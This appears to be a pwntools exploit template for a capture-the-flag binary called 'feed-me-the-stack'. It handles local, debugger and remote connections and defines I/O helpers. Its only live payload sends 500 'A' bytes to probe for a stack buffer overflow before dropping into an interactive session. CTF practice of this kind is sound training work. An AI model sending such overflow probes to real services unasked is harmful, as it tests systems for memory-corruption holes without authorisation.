#!/usr/bin/env python3
from pwn import *

exe = ELF("./feed-me-the-stack_patched")
context.binary = exe

# Usage examples:
#   ./exploit.py                → remote (default)
#   ./exploit.py LOCAL          → local process
#   ./exploit.py LOCAL GDB      → local + gdb attach


def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r, gdbscript=gdbscript)
    else:
        r = remote("addr", 1337)
    return r


gdbscript = """
# Examples:
# b *main
# b *main+0x123
# ni
# c
continue
""".strip()

# Shortcuts (after io = conn())
s = lambda x: io.send(x)  # send raw bytes
sl = lambda x: io.sendline(x)  # send + \n
sa = lambda x, y: io.sendafter(x, y)  # wait for x → send y
sla = lambda x, y: io.sendlineafter(x, y)  # wait for x → sendline y
ru = lambda x: io.recvuntil(x)  # recv until x (include x)
rv = lambda n: io.recv(n)  # recv exactly n bytes
rl = lambda: io.recvline()  # recv until \n
ra = lambda: io.recvall()  # recv everything left

io = None


def main():
    global io
    io = conn()

    # ────── exploit starts here ──────
    # sla(b'choice: ', b'1')
    # ru(b'leak = ')
    # leak = int(rl().strip(), 16)
    # payload = flat(...)
    # sl(payload)

    payload = b"A" * 500
    sla(b":", payload)

    io.interactive()


if __name__ == "__main__":
    main()
